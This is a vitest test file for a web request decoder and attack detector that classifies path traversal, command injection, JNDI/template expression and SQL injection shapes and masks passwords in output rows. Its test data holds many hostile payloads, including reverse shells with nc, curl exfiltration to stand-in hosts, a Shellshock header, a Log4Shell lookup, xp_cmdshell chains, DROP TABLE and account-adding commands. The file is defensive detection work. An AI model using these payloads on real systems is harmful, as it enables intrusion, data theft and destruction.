import { describe, it, expect } from "vitest";
import { maskForCut } from "../../src/analysis/cutMasked.js";
import {
  decodeRequestTarget,
  escapeControlChars,
  inspectRequestFields,
  webAttackSignal,
  clipField,
  MAX_FIELD,
} from "../../src/analysis/webRequestDecode.js";

// #930 item 3: a bounded decoder and CONTEXTUAL attack shapes. Bare fragments never fire; the
// decoder never evaluates anything; the whole field is inspected up to a real bound.

describe("decodeRequestTarget", () => {
  it("decodes one, two and three layers and reports the pass count", () => {
    expect(decodeRequestTarget("/a%2Fb").decoded).toBe("/a/b");
    expect(decodeRequestTarget("/a%252Fb")).toMatchObject({ decoded: "/a/b", passes: 2 });
    expect(decodeRequestTarget("/a%25252Fb")).toMatchObject({ decoded: "/a/b", passes: 3 });
  });
  it("stops at three passes — a fourth layer stays encoded", () => {
    expect(decodeRequestTarget("/a%2525252Fb").decoded).toBe("/a%2Fb");
  });
  it("turns + into a space in the query only, and handles %uXXXX", () => {
    expect(decodeRequestTarget("/a+b?q=c+d").decoded).toBe("/a+b?q=c d");
    expect(decodeRequestTarget("/x?q=%u0041").decoded).toBe("/x?q=A");
  });
  it("leaves malformed escapes as-is and says so", () => {
    for (const bad of ["/x%", "/x%zz", "/x%2", "/x%u12"]) {
      const r = decodeRequestTarget(bad);
      expect(r.decoded, bad).toBe(bad);
      expect(r.malformed, bad).toBe(true);
    }
  });
  it("decodes the whole field, so a payload at the far end is found", () => {
    const r = decodeRequestTarget(`/x?pad=${"a".repeat(60000)}&cmd=%3Bid`);
    expect(r.decoded.endsWith("&cmd=;id")).toBe(true);
  });
  it("is safe on garbage", () => {
    for (const g of ["", "%", "%%%%", "%00%00", "%uD800", " ", "?".repeat(10)]) {
      expect(() => decodeRequestTarget(g), g).not.toThrow();
    }
  });
  it("finishes a pathological body quickly", () => {
    const t0 = performance.now();
    decodeRequestTarget("%".repeat(MAX_FIELD));
    decodeRequestTarget("../".repeat(MAX_FIELD / 3));
    expect(performance.now() - t0).toBeLessThan(200);
  });
});

describe("escapeControlChars", () => {
  it("renders C0, DEL and C1 as visible tokens so a decoded NUL never reaches case text", () => {
    expect(escapeControlChars("a\x00b\x1fc\x7fd\x85e")).toBe("a\\x00b\\x1fc\\x7fd\\x85e");
    expect(escapeControlChars("plain")).toBe("plain");
  });
});

describe("clipField", () => {
  it("passes a field at the bound through and clips one past it, reporting the true length", () => {
    expect(clipField("a".repeat(MAX_FIELD))).toEqual({ text: "a".repeat(MAX_FIELD), oversized: null });
    const r = clipField("a".repeat(MAX_FIELD + 5));
    expect(r.text).toHaveLength(MAX_FIELD);
    expect(r.oversized).toBe(MAX_FIELD + 5);
  });
});

describe("webAttackSignal", () => {
  const fires = (s: string): string[] => webAttackSignal(s)?.families ?? [];

  it("traversal: a segment followed by a sensitive target", () => {
    expect(fires("/../../../etc/passwd")).toEqual(["traversal"]);
    expect(fires("/img?f=..\\..\\windows\\win.ini")).toEqual(["traversal"]);
    expect(fires("/api?p=../.env")).toEqual(["traversal"]);
  });
  it("traversal: a relative image path or a lone segment is not a signal", () => {
    expect(fires("/assets/../images/logo.png")).toEqual([]);
    expect(fires("/cms?page=../..")).toEqual([]);
  });

  it("cmd: an interpreter or transfer tool with an argument after any separator", () => {
    expect(fires("/index.php?cmd=;cat /etc/passwd")).toContain("cmd");
    expect(fires("/x?q=a && curl http://evil/x.sh")).toContain("cmd");
    expect(fires("/x?q=`nc -e /bin/sh 1.2.3.4 4444`")).toContain("cmd");
    expect(fires("/x?q=$(powershell -enc AAAA)")).toContain("cmd");
    expect(fires("/x?q=a|wget http://evil/x")).toContain("cmd");
  });
  it("cmd: a tool named by its path is the tool — the Shellshock User-Agent shape", () => {
    expect(
      webAttackSignal("() { :; }; /bin/bash -c 'curl http://evil.example.invalid/x'", false)?.families,
    ).toEqual(["cmd"]);
    expect(fires("/x?q=;/usr/bin/python3 -c 'import os'")).toContain("cmd");
    expect(fires("/x?cmd=C:\\Windows\\System32\\cmd.exe /c whoami")).toContain("cmd");
    expect(fires("/docs/bin/bash/usage")).toEqual([]); // a path, not a command
  });

  it("cmd: the free tier fires bare after any separator", () => {
    expect(fires("/x?q=;whoami")).toContain("cmd");
    expect(fires("/x?q=|whoami")).toContain("cmd");
    expect(fires("/x?q=|netstat")).toContain("cmd");
  });
  it("cmd: the strict tier fires bare after ; && || ` $( and after a bare pipe only with a flag or an absolute path", () => {
    expect(fires("/x?q=;id")).toContain("cmd");
    expect(fires("/x?q=;hostname")).toContain("cmd");
    expect(fires("/x?q=$(uname)")).toContain("cmd");
    expect(fires("/x?q=x|uname -a")).toContain("cmd");
    expect(fires("/x?q=x|id -u")).toContain("cmd");
    expect(fires("/x?q=x|hostname -f")).toContain("cmd");
    expect(fires("/x?q=x|ls /tmp")).toContain("cmd");
    expect(fires("/api?fields=name|id")).toEqual([]);
    expect(fires("/api?fields=name|hostname")).toEqual([]);
    expect(fires("/api?fields=user|uname&sort=asc")).toEqual([]);
    expect(fires("/x?q=|ls tmp")).toEqual([]); // the stated cost
  });
  it("cmd: bare fragments and matrix parameters are not signals", () => {
    expect(fires("/bin/sh/docs")).toEqual([]);
    expect(fires("/api?filter=a|b")).toEqual([]);
    expect(fires("/search?q=nc")).toEqual([]);
    expect(fires("/path;jsessionid=abc")).toEqual([]);
    expect(fires("/x;id=5")).toEqual([]);
  });

  it("expression: jndi, a nested lookup, and a template expression with an operator or call", () => {
    expect(fires("/x?u=${jndi:ldap://evil/a}")).toContain("expression");
    expect(fires("/x?u=${${lower:j}ndi:ldap://evil/a}")).toContain("expression");
    expect(fires("/x?name={{7*7}}")).toContain("expression");
    expect(fires("/x?name=#{7*7}")).toContain("expression");
    expect(fires("/x?name=${T(java.lang.Runtime)}")).toContain("expression");
  });
  it("expression: a plain placeholder is not a signal", () => {
    expect(fires("/x?msg=${price}")).toEqual([]);
    expect(fires("/x?tpl={{name}}")).toEqual([]);
  });

  it("sqli: multi-token shapes with structure", () => {
    expect(fires("/x?id=1 union select 1,2,3")).toContain("sqli");
    expect(fires("/x?id=1 union all select 1")).toContain("sqli");
    expect(fires("/x?id=1' or 1=1--")).toContain("sqli");
    expect(fires("/x?id=1' or 'a'='a")).toContain("sqli");
    expect(fires("/x?id=1' and sleep(5)--")).toContain("sqli");
    expect(fires("/x?id=1; waitfor delay '0:0:5'")).toContain("sqli");
    expect(fires("/x?id=1 or benchmark(1000000,md5(1))")).toContain("sqli");
    expect(fires("/x?id=1; drop table users")).toContain("sqli");
  });
  it("sqli: a function name in a docs or search path is not a signal", () => {
    expect(fires("/docs/sleep(")).toEqual([]);
    expect(fires("/search?q=sleep%28")).toEqual([]);
    expect(fires("/search?q=select name from users")).toEqual([]);
  });

  it.each([
    "/x?id=1';ALTER TABLE users RENAME COLUMN a TO b;--",
    "/x?id=1;ALTER ROLE app SUPERUSER",
    "/x?id=1) ; alter system set log_statement to 'none'",
    "/x?id=1'];ALTER LOGIN sa ENABLE",
    '/x?id=1";ALTER DATABASE "shop" SET TRUSTWORTHY ON',
    "/x?id=1;CREATE EXTENSION dblink",
    "/x?id=1';CREATE OR REPLACE FUNCTION run(text) RETURNS int",
    "/x?id=1;create procedure p1 as select 1",
    "/x?id=1');CREATE USER helper WITH PASSWORD 'x'",
    "/x?id=1;CREATE LOGIN [helper] WITH PASSWORD='x'",
    "/x?id=1;CREATE ROLE helper LOGIN",
    "/x?id=1';TRUNCATE TABLE audit_log",
    "/x?id=1;GRANT ALL PRIVILEGES ON DATABASE shop TO helper",
    "/x?id=1';GRANT pg_execute_server_program TO helper",
    "/x?id=1);REVOKE SELECT ON orders FROM app",
    "/x?id=1'/**/;/**/ALTER/**/TABLE/**/users/**/ADD/**/c/**/int",
  ])("sqli: a stacked statement that changes structure or accounts: %s (#4159)", (target) => {
    expect(fires(target)).toEqual(["sqli"]);
  });

  it.each([
    "/x?id=1';CREATE TABLE t(a int)",
    "/x?id=1;CREATE VIEW v AS select 1",
    "/x?id=1;CREATE INDEX i ON t(a)",
    "/x?id=1;CREATE TEMP TABLE t(a int)",
    "/x?q=jobs;create a resume",
    "/x?q=1; grant applications open",
    "/x?q=color=red;alter=1",
    "/x?q=how to alter table users",
  ])("sqli: ordinary text and CREATE TABLE / VIEW / INDEX stay quiet: %s (#4159)", (target) => {
    expect(fires(target)).toEqual([]);
  });

  it("sqli: a browser string is no stacked statement (#4159)", () => {
    const ua = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0";
    expect(webAttackSignal(ua, false)).toBeNull();
  });

  it("sqli: two statements are two identities, a cache-busting parameter is not one (#4159)", () => {
    const digest = (target: string) =>
      inspectRequestFields({ target, referer: "", ua: "" }).inspection?.digest;
    const rename = digest("/x?id=1';ALTER TABLE users RENAME COLUMN a TO b;--&_=1");
    expect(rename).toMatch(/^[0-9a-f]{16}$/);
    expect(digest("/x?id=1';ALTER TABLE users RENAME COLUMN a TO b;--&_=2")).toBe(rename);
    expect(digest("/x?id=1';ALTER TABLE users RENAME COLUMN a TO b&_=3")).toBe(
      digest("/x?id=1';ALTER TABLE users RENAME COLUMN a TO b&_=4"),
    );
    expect(digest("/x?id=1';ALTER TABLE users RENAME COLUMN a TO c;--&_=1")).not.toBe(rename);
  });

  describe("a stacked DROP, INSERT, UPDATE, DELETE or EXEC keeps its statement (#4217)", () => {
    const digest = (target: string) =>
      inspectRequestFields({ target, referer: "", ua: "" }).inspection?.digest;
    const shown = (target: string) => webAttackSignal(target)?.matches[0].excerpt ?? "";
    // The row as an importer writes it, masked the way it is for the AI.
    const maskedRow = (target: string) =>
      maskForCut(`[match: "${shown(target)}"] GET /page (host shop.example.test) (ua 'probe')`);

    it.each([
      ["DROP TABLE users", "DROP TABLE orders"],
      ["UPDATE users SET a=1", "UPDATE uploads SET a=1"],
      ["DELETE FROM users", "DELETE FROM orders"],
      ["INSERT INTO users VALUES (1)", "INSERT INTO admins VALUES (1)"],
      ["EXEC xp_cmdshell 'whoami'", "EXEC xp_cmdshell 'ipconfig /all'"],
      ["UPDATE users SET k='a-1'", "UPDATE users SET k='a-2'"],
    ])("two statements are two identities: %s | %s", (one, two) => {
      const first = digest(`/x?id=1;${one}`);
      expect(first).toMatch(/^[0-9a-f]{16}$/);
      expect(digest(`/x?id=1;${two}`)).not.toBe(first);
      expect(shown(`/x?id=1;${one}`)).toBe(`;${one}`);
    });

    it.each(["DROP TABLE users", "ALTER TABLE users ADD c int"])(
      "padding around the statement is no new identity: %s",
      (statement) => {
        const first = digest(`/x?id=1;${statement}`);
        expect(digest(`/x?id=1;${statement}&_=1`)).toBe(first);
        expect(digest(`/x?id=1;${statement}&_=2`)).toBe(first);
        expect(digest(`/x?id=1;${statement}-- aaaa`)).toBe(first);
        expect(digest(`/x?id=1;${statement}-- bbbb`)).toBe(first);
        expect(digest(`/x?pad=zzz&id=77771;${statement}`)).toBe(first);
      },
    );

    it.each([
      ["a value longer than the shown match", `password='${"Zq7".repeat(20)}'`],
      ["a value that opens at the end of the shown match", `nickname='abcdefghijkl', k='x', password='Zq7'`],
      ["a value the request itself closes", "password='Zq7Zq7"],
      ["a value that holds a separator", "password='Zq7Zq7;Zq7'"],
      ["a value that holds two hyphens", "password='Zq7Zq7--Zq7'"],
    ])("masking hides the password and not the rest of the row: %s", (_what, set) => {
      const target = `/x?id=1;UPDATE users SET ${set}`;
      expect(shown(target).length).toBeLessThanOrEqual(60);
      const row = maskedRow(target);
      expect(row).not.toContain("Zq7");
      expect(row).toContain("] GET /page (host shop.example.test) (ua 'probe')");
    });

    it("never opens a quote of its own, wherever the shown match is cut", () => {
      for (let pad = 1; pad <= 60; pad++) {
        const text = shown(`/x?id=1;UPDATE users SET ${"n".repeat(pad)}='abcdef', b='c'`);
        expect(text.length, text).toBeLessThanOrEqual(60);
        expect(text.split("'").length % 2, text).toBe(1);
      }
    });

    it("the shown match of the other rules is as it was", () => {
      expect(shown("/x?id=1; waitfor delay '0:0:5'")).toBe("; waitfor delay '");
      expect(shown("/x?id=1' or 1=1--")).toBe("' or 1=1");
    });
  });

  describe("different commands and statements are different identities (#4232)", () => {
    const digest = (target: string) =>
      inspectRequestFields({ target, referer: "", ua: "" }).inspection?.digest;
    const signal = (target: string) => webAttackSignal(target);
    const shown = (target: string) => signal(target)?.matches[0].excerpt ?? "";
    // The row as an importer writes it, masked the way it is for the AI.
    const maskedRow = (target: string) =>
      maskForCut(`[match: "${shown(target)}"] GET /page.aspx (host shop.example.test) (ua 'probe')`);
    // Plainly synthetic base64: letters only, long enough to be read as an encoded block.
    const block = (tail: string) => `${"QUJD".repeat(75)}${tail}`;

    it.each([
      ["cmd /c whoami", "cmd /c net user"],
      ["bash -c 'id'", "bash -c 'cat /etc/passwd'"],
      ["ls -la /var/www", "ls -la /home"],
      ["whoami /priv", "whoami /groups"],
      ["netstat -ano", "netstat -rn"],
      ["cmd /c cd X & whoami", "cmd /c cd X & ipconfig"],
      ["ls /home && id", "ls /root && id"],
    ])("two commands in a cmd parameter: %s | %s", (one, two) => {
      const first = digest(`/up.aspx?cmd=${one}`);
      expect(first).toMatch(/^[0-9a-f]{16}$/);
      expect(digest(`/up.aspx?cmd=${two}`)).not.toBe(first);
      expect(shown(`/up.aspx?cmd=${one}`)).toBe(one);
      expect(shown(`/up.aspx?cmd=${two}`)).toBe(two);
    });

    it.each([
      [";net user", ";net localgroup administrators"],
      [";cat /etc/passwd;id", ";cat /etc/passwd;uname -a"],
    ])("two commands behind a separator: %s | %s", (one, two) => {
      expect(digest(`/x?q=a${two}`)).not.toBe(digest(`/x?q=a${one}`));
      expect(shown(`/x?q=a${one}`)).toBe(one);
      expect(shown(`/x?q=a${two}`)).toBe(two);
    });

    it("two encoded PowerShell scripts that start the same", () => {
      const target = (tail: string) => `/up.aspx?cmd=powershell -nop -w hidden -enc ${block(tail)}`;
      expect(digest(target("Rlhb"))).not.toBe(digest(target("Rlhc")));
      expect(digest(`${target("Rlhb")}&_=1`)).toBe(digest(target("Rlhb")));
    });

    it("two commands in a Shellshock User-Agent", () => {
      const ua = (command: string) =>
        inspectRequestFields({ target: "/", referer: "", ua: `() { :; }; /bin/bash -c '${command}'` })
          .inspection?.digest;
      expect(ua("id")).toMatch(/^[0-9a-f]{16}$/);
      expect(ua("uname -a")).not.toBe(ua("id"));
    });

    it("padding around a command is no new identity", () => {
      const first = digest("/up.aspx?cmd=cmd /c whoami");
      expect(digest("/up.aspx?cmd=cmd /c whoami&_=1")).toBe(first);
      expect(digest("/up.aspx?_=2&cmd=cmd /c whoami&rand=7")).toBe(first);
      expect(digest("/x?q=aaaa;net user")).toBe(digest("/x?q=bbbbbb;net user"));
    });

    it.each([
      ["1' OR 1=1;DROP TABLE users", "1' OR 1=1;DROP TABLE orders", "' OR 1=1;DROP TABLE users"],
      [
        "1' OR 1=1;EXEC xp_cmdshell 'whoami'",
        "1' OR 1=1;EXEC xp_cmdshell 'net user'",
        "' OR 1=1;EXEC xp_cmdshell 'whoami'",
      ],
      [
        "1 UNION SELECT 1,2;DROP TABLE users",
        "1 UNION SELECT 1,2;DROP TABLE orders",
        "UNION SELECT 1,2;DROP TABLE users",
      ],
      [
        "1;UPDATE users SET a=1 WHERE id=5 AND b=1",
        "1;UPDATE accounts SET a=1 WHERE id=5 AND b=1",
        ";UPDATE users SET a=1 WHERE id=5 AND b=1",
      ],
      [
        "1;DELETE FROM users WHERE id=1 OR 1=1",
        "1;DELETE FROM orders WHERE id=1 OR 1=1",
        ";DELETE FROM users WHERE id=1 OR 1=1",
      ],
      ["1;DROP TABLE a;DROP TABLE b", "1;DROP TABLE a;DROP TABLE c", ";DROP TABLE a;DROP TABLE b"],
    ])("a statement beside another SQL shape counts: %s | %s", (one, two, match) => {
      const first = digest(`/x?id=${one}`);
      expect(digest(`/x?id=${two}`)).not.toBe(first);
      expect(signal(`/x?id=${one}`)?.families).toEqual(["sqli"]);
      expect(shown(`/x?id=${one}`)).toBe(match);
      for (const tail of ["&_=1", "&_=2", "-- aaaa", "-- bbbb"]) {
        expect(digest(`/x?id=${one}${tail}`), tail).toBe(first);
      }
    });

    it("two chains that turn on xp_cmdshell and run different commands", () => {
      const chain = (command: string) =>
        `/x?id=1;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell '${command}'`;
      expect(digest(chain("net user"))).not.toBe(digest(chain("whoami")));
    });

    it("an always-true condition alone is shown as before", () => {
      expect(shown("/x?id=1' or 1=1")).toBe("' or 1=1");
    });

    it("masking hides an encoded block wherever the shown match is cut", () => {
      for (let pad = 0; pad <= 45; pad++) {
        for (const quote of ["", '"', "'"]) {
          const command = `cmd /c ${"n".repeat(pad)} ${quote}powershell -ep bypass -enc ${block("Rlhb")}`;
          const target = `/page.aspx?cmd=${command}`;
          expect(shown(target).length, command).toBeLessThanOrEqual(60);
          const row = maskedRow(target);
          expect(row, command).not.toContain("QUJD");
          expect(row, command).toContain("GET /page.aspx (host shop.example.test) (ua 'probe')");
        }
      }
    });

    it("an encoded block that ends where an open quote moves the cut stays hidden", () => {
      for (let length = 16; length <= 24; length++) {
        const command = `cmd /c "powershell -ep bypass -enc ${"QUJD".repeat(6).slice(0, length)}`;
        expect(maskedRow(`/page.aspx?cmd=${command}`), command).not.toContain("QUJD");
      }
    });

    it("a quoted password in a command hides itself and not the rest of the row", () => {
      for (let pad = 0; pad <= 45; pad++) {
        const command = `powershell -c "${"n".repeat(pad)};$password='${"Zq7".repeat(20)}'"`;
        const row = maskedRow(`/page.aspx?cmd=${command}`);
        expect(row, command).not.toContain("Zq7");
        expect(row, command).toContain("GET /page.aspx (host shop.example.test) (ua 'probe')");
      }
    });
  });

  describe("the match starts at the first command or statement of a chain (#4247)", () => {
    const digest = (target: string) =>
      inspectRequestFields({ target, referer: "", ua: "" }).inspection?.digest;
    const shown = (target: string) => webAttackSignal(target)?.matches[0].excerpt ?? "";
    const START = "GET /page.aspx (host shop.example.test) (ua 'probe')";
    // The row as an importer writes it, masked the way it is for the AI.
    const maskedRow = (target: string) => maskForCut(`[match: "${shown(target)}"] ${START}`);

    it.each([
      ["cd /var/www && ls -la", "cd /home && ls -la"],
      ["cd /var/www;ls", "cd /home;ls"],
      ["cd /d C:\\inetpub && dir", "cd /d C:\\backup && dir"],
      ["tar cz /etc | curl -T - http://192.0.2.7/", "tar cz /srv | curl -T - http://192.0.2.7/"],
      ["rm /tmp/a;wget http://192.0.2.7/x", "mkdir /tmp/a;wget http://192.0.2.7/x"],
    ])("in a cmd parameter: %s | %s", (one, two) => {
      const first = digest(`/up.aspx?cmd=${one}`);
      expect(first).toMatch(/^[0-9a-f]{16}$/);
      expect(digest(`/up.aspx?cmd=${two}`)).not.toBe(first);
      expect(shown(`/up.aspx?cmd=${one}`)).toBe(one);
      expect(shown(`/up.aspx?cmd=${two}`)).toBe(two);
      for (const same of [`cmd=${one}&_=1`, `_=9&cmd=${one}`]) {
        expect(digest(`/up.aspx?${same}`), same).toBe(first);
      }
    });

    it.each([
      ["c=", "cd /var/www;ls -la", "cd /home;ls -la"],
      ["ip=127.0.0.1", ";cat /etc/passwd|nc 192.0.2.7 4444", ";cat /etc/shadow|nc 192.0.2.7 4444"],
      ["ip=127.0.0.1", ";id;wget http://192.0.2.7/x", ";uname -a;wget http://192.0.2.7/x"],
      ["ip=127.0.0.1", ";cd /var/www;ls -la", ";cd /home;ls -la"],
    ])("in another parameter: %s%s | %s", (param, one, two) => {
      const first = digest(`/x?${param}${one}`);
      expect(first).toMatch(/^[0-9a-f]{16}$/);
      expect(digest(`/x?${param}${two}`)).not.toBe(first);
      expect(shown(`/x?${param}${one}`)).toBe(one);
      expect(shown(`/x?${param}${two}`)).toBe(two);
      for (const same of [`${param}${one}&_=1`, `_=9&${param}${one}`]) {
        expect(digest(`/x?${same}`), same).toBe(first);
      }
    });

    it("text in front of the first separator is still padding", () => {
      expect(digest("/x?q=aaaa;id;ls")).toBe(digest("/x?q=bbbbbb;id;ls"));
      expect(shown("/x?q=aaaa;id;ls")).toBe(";id;ls");
    });

    it("a command in one parameter does not hide the command in the next one", () => {
      const target = (path: string) => `/x?a=1;id&b=2;curl http://192.0.2.7/${path}`;
      expect(digest(target("x"))).not.toBe(digest(target("y")));
    });

    it("keeps the recognised command when the text in front of it is past the length bound", () => {
      const target = `/x?cmd=${"a".repeat(9000)};wget http://192.0.2.7/x`;
      expect(shown(target)).toBe(";wget http://192.0.2.7/x");
    });

    it("blanks in front of a command do not hide it", () => {
      expect(shown(`/x?cmd=${" ".repeat(9000)}whoami`)).toBe("whoami");
    });

    it.each([
      [
        "1;ALTER TABLE users ADD c int;DROP TABLE logs",
        "1;ALTER TABLE orders ADD c int;DROP TABLE logs",
        "1;ALTER TABLE users ADD c int;DROP TABLE logs",
      ],
      [
        "1' OR 1=1;ALTER TABLE users ADD c int;DROP TABLE logs",
        "1' OR 1=1;ALTER TABLE orders ADD c int;DROP TABLE logs",
        "' OR 1=1;ALTER TABLE users ADD c int;DROP TABLE logs",
      ],
      [
        "1;CREATE LOGIN bob WITH CHECK_POLICY=OFF;EXEC sp_who",
        "1;CREATE LOGIN eve WITH CHECK_POLICY=OFF;EXEC sp_who",
        "1;CREATE LOGIN bob WITH CHECK_POLICY=OFF;EXEC sp_who",
      ],
    ])("a structure or account statement in front of a stacked one: %s | %s", (one, two, match) => {
      const first = digest(`/x?id=${one}`);
      expect(digest(`/x?id=${two}`)).not.toBe(first);
      expect(webAttackSignal(`/x?id=${one}`)?.families).toEqual(["sqli"]);
      expect(shown(`/x?id=${one}`)).toBe(match);
      expect(digest(`/x?id=${one}&_=1`)).toBe(first);
    });

    it("a DROP far behind the ALTER is part of the match too", () => {
      const target = (table: string, dropped: string) =>
        `/x?id=1;ALTER TABLE ${table} ADD ${"c".repeat(260)} int;DROP TABLE ${dropped}`;
      const first = digest(target("users", "logs"));
      expect(digest(target("orders", "logs"))).not.toBe(first);
      expect(digest(target("users", "audit"))).not.toBe(first);
    });

    it.each([
      "cmd=net user bob Zq7Zq7 /add",
      "cmd=net user /add bob Zq7Zq7",
      "cmd=C:\\Windows\\System32\\net.exe user bob Zq7Zq7 /add",
      "exec=net1 user bob Zq7Zq7 /add",
      "cmd=net localgroup administrators bob /add",
      "cmd=cd C:\\ & net user bob Zq7Zq7 /ADD",
    ])("a request that adds an account counts: %s", (query) => {
      expect(fires(`/up.aspx?${query}`)).toEqual(["cmd"]);
      expect(digest(`/up.aspx?${query}`)).not.toBe(digest(`/up.aspx?${query.replace("bob", "eve")}`));
      expect(shown(`/up.aspx?${query}`)).toBe(query.slice(query.indexOf("=") + 1));
    });

    it.each([
      "cmd=net user",
      "cmd=net user bob",
      "cmd=net user /domain",
      "cmd=net use",
      "cmd=dir",
      "cmd=cd /x",
      "q=how to run net user bob pw /add",
    ])("an ordinary value stays quiet: %s", (query) => {
      expect(fires(`/up.aspx?${query}`)).toEqual([]);
    });

    it.each([
      ["a new login", (pad: string) => `id=1;CREATE LOGIN ${pad} WITH PASSWORD='Zq7Zq7Zq7'`],
      ["a new login, spaced", (pad: string) => `id=1;CREATE LOGIN ${pad} WITH PASSWORD = 'Zq7Zq7Zq7'`],
      [
        "a new login in front of EXEC",
        (pad: string) => `id=1;CREATE LOGIN ${pad} WITH PASSWORD='Zq7Zq7Zq7';EXEC sp_who`,
      ],
      ["a value left open", (pad: string) => `id=1;UPDATE users SET a='${pad} password=Zq7Zq7Zq7`],
      ["a database client", (pad: string) => `cmd=mysql -h ${pad} --password=Zq7Zq7Zq7 -e status`],
      ["a client in quotes", (pad: string) => `cmd=bash -c "mysql -h ${pad} --password=Zq7Zq7Zq7"`],
      ["a password behind a colon", (pad: string) => `cmd=cmd /c echo ${pad} password: Zq7Zq7Zq7`],
      ["an empty password", (pad: string) => `cmd=mysql -h ${pad} --password=`],
    ])("masking keeps the rest of the row wherever the match is cut: %s", (_what, query) => {
      for (let pad = 1; pad <= 60; pad++) {
        const target = `/page.aspx?${query("n".repeat(pad))}`;
        expect(shown(target).length, target).toBeLessThanOrEqual(60);
        const row = maskedRow(target);
        expect(row, target).not.toContain("Zq7");
        expect(row, target).toContain(START);
      }
    });

    it("a command that ends in a drive letter is shown whole", () => {
      expect(shown("/x?cmd=cmd /c dir C:")).toBe("cmd /c dir C:");
    });
  });

  describe("a change of folder joined to a command with one & (#4257)", () => {
    const digest = (target: string) =>
      inspectRequestFields({ target, referer: "", ua: "" }).inspection?.digest;

    it.each([
      ["cd /d C:\\inetpub & dir", "cd /d C:\\backup & dir"],
      ["cd ..&dir", "cd ..&whoami"],
      ['cd /d "C:\\inetpub"&whoami&echo [S]', 'cd /d "C:\\backup"&whoami&echo [S]'],
      ["chdir C:\\ & type C:\\boot.ini", "chdir C:\\ & type C:\\win.ini"],
      ["cd C:\\inetpub & cmd /c ver", "cd C:\\backup & cmd /c ver"],
    ])("is a command of its own: %s | %s", (one, two) => {
      const first = digest(`/up.aspx?cmd=${one}`);
      expect(first).toMatch(/^[0-9a-f]{16}$/);
      expect(digest(`/up.aspx?cmd=${two}`)).not.toBe(first);
      for (const command of [one, two]) {
        const signal = webAttackSignal(`/up.aspx?cmd=${command}`);
        expect(signal?.families, command).toEqual(["cmd"]);
        expect(signal?.matches[0].excerpt).toBe(command);
      }
      for (const same of [`cmd=${one}&_=1`, `_=9&cmd=${one}`]) {
        expect(digest(`/up.aspx?${same}`), same).toBe(first);
      }
    });

    it.each([
      "cmd=cd /x",
      "cmd=cd",
      "cmd=cd /x&id=3",
      "cmd=cd /x&format=json",
      "cmd=cd /x&_=1",
      "cmd=cd /x&env=prod",
      "cmd=cd&dir=asc",
      "cmd=cd&dir",
      "command=ls&format=json",
      "cmd=list&id",
      "cmd=cdrom&id",
      "system=Windows 10&hostname",
      "command=cd rack&type=2",
      "q=cd rack & net",
      "cmd=cd C:\\inetpub & foo.exe",
    ])("an ordinary query stays quiet: %s", (query) => {
      expect(fires(`/up.aspx?${query}`)).toEqual([]);
    });
  });

  it("returns the full match for identity and a bounded, escaped excerpt for display", () => {
    const long = `/x?q=;curl http://evil/${"a".repeat(200)}`;
    const r = webAttackSignal(long)!;
    expect(r.matches[0].family).toBe("cmd");
    expect(r.matches[0].match.length).toBeGreaterThan(60);
    expect(r.matches[0].match.length).toBeLessThanOrEqual(512);
    expect(r.matches[0].excerpt.length).toBeLessThanOrEqual(60);
    const nul = webAttackSignal("/x?q=;id\x00")!;
    expect(nul.matches[0].excerpt).not.toMatch(/\x00/);
  });

  it("survives every pathological input at the field bound in linear time", () => {
    // Each shape targets one rule's prefix; the whole table runs through webAttackSignal.
    const shapes = [
      "../".repeat(MAX_FIELD / 3),
      "..\\".repeat(MAX_FIELD / 3),
      ";".repeat(MAX_FIELD),
      "${".repeat(MAX_FIELD / 2),
      "{{".repeat(MAX_FIELD / 2),
      "1 or ".repeat(MAX_FIELD / 5),
      "a".repeat(MAX_FIELD),
      "' or 1".repeat(MAX_FIELD / 6),
      "union select ".repeat(MAX_FIELD / 13),
      "/**/".repeat(MAX_FIELD / 4),
      "x|id ".repeat(MAX_FIELD / 5),
      "1;alter table ".repeat(MAX_FIELD / 14),
      "1;grant all ".repeat(MAX_FIELD / 12),
      `1;grant ${"a_".repeat(MAX_FIELD / 2 - 8)}`,
      `1;${" ".repeat(MAX_FIELD - 2)}`,
      "1;drop a-".repeat(MAX_FIELD / 9),
      ";update a".repeat(MAX_FIELD / 9),
      "=".repeat(MAX_FIELD),
      "&cmd=ls".repeat(MAX_FIELD / 7),
      `/x?${"&cmd=ls".repeat(MAX_FIELD / 7 - 1)}`,
      `/x?${"&cmd=cmd ".repeat(MAX_FIELD / 9 - 1)}`,
      `/x?q=a${";id ".repeat(MAX_FIELD / 4 - 2)}`,
      "1 or 1=1;drop a".repeat(MAX_FIELD / 15),
      `/x?q=a${";cd ".repeat(MAX_FIELD / 4 - 2)}`,
      `/x?q=a${"cd a;".repeat(MAX_FIELD / 5 - 2)};id`,
      `/x?cmd=${" net user".repeat(MAX_FIELD / 9 - 2)}`,
      `/x?${"&cmd=net user a".repeat(MAX_FIELD / 15 - 1)}`,
      `/x?${"&a=;".repeat(MAX_FIELD / 4 - 2)};id`,
      "1;alter table a;drop b".repeat(MAX_FIELD / 22),
      `/x?cmd=cd ${"& ".repeat(MAX_FIELD / 2 - 8)}`,
      `/x?cmd=cd ${"&cd ".repeat(MAX_FIELD / 4 - 4)}`,
      `/x?cmd=cd ${"&cmd ".repeat(MAX_FIELD / 5 - 4)}`,
      `/x?${"&cmd=cd a".repeat(MAX_FIELD / 9 - 1)}`,
    ];
    for (const shape of shapes) {
      const t0 = performance.now();
      webAttackSignal(shape);
      expect(performance.now() - t0, shape.slice(0, 12)).toBeLessThan(200);
    }
  });

  it("does not let a literal plus from %2B become a space on the second pass", () => {
    const t = decodeRequestTarget("/x?q=%24%7B7%2B7%7D");
    expect(t.decoded).toBe("/x?q=${7+7}");
    expect(fires(t.decoded)).toContain("expression");
  });

  it("treats a decoded newline as a separator and a SQL comment as whitespace", () => {
    expect(fires(decodeRequestTarget("/x?q=foo%0Aid").decoded)).toContain("cmd");
    expect(fires(decodeRequestTarget("/x?q=foo%0Acurl%20http://evil/x").decoded)).toContain("cmd");
    expect(fires(decodeRequestTarget("/x?id=1%20UNION%2F**%2FSELECT%201").decoded)).toContain("sqli");
    expect(fires(decodeRequestTarget("/x?id=1'%2F**%2FOR%2F**%2F1=1").decoded)).toContain("sqli");
  });

  it("fires on an exec-named parameter without a separator", () => {
    expect(fires("/shell.php?cmd=whoami")).toContain("cmd");
    expect(fires(decodeRequestTarget("/shell.php?cmd=cat+/etc/passwd").decoded)).toContain("cmd");
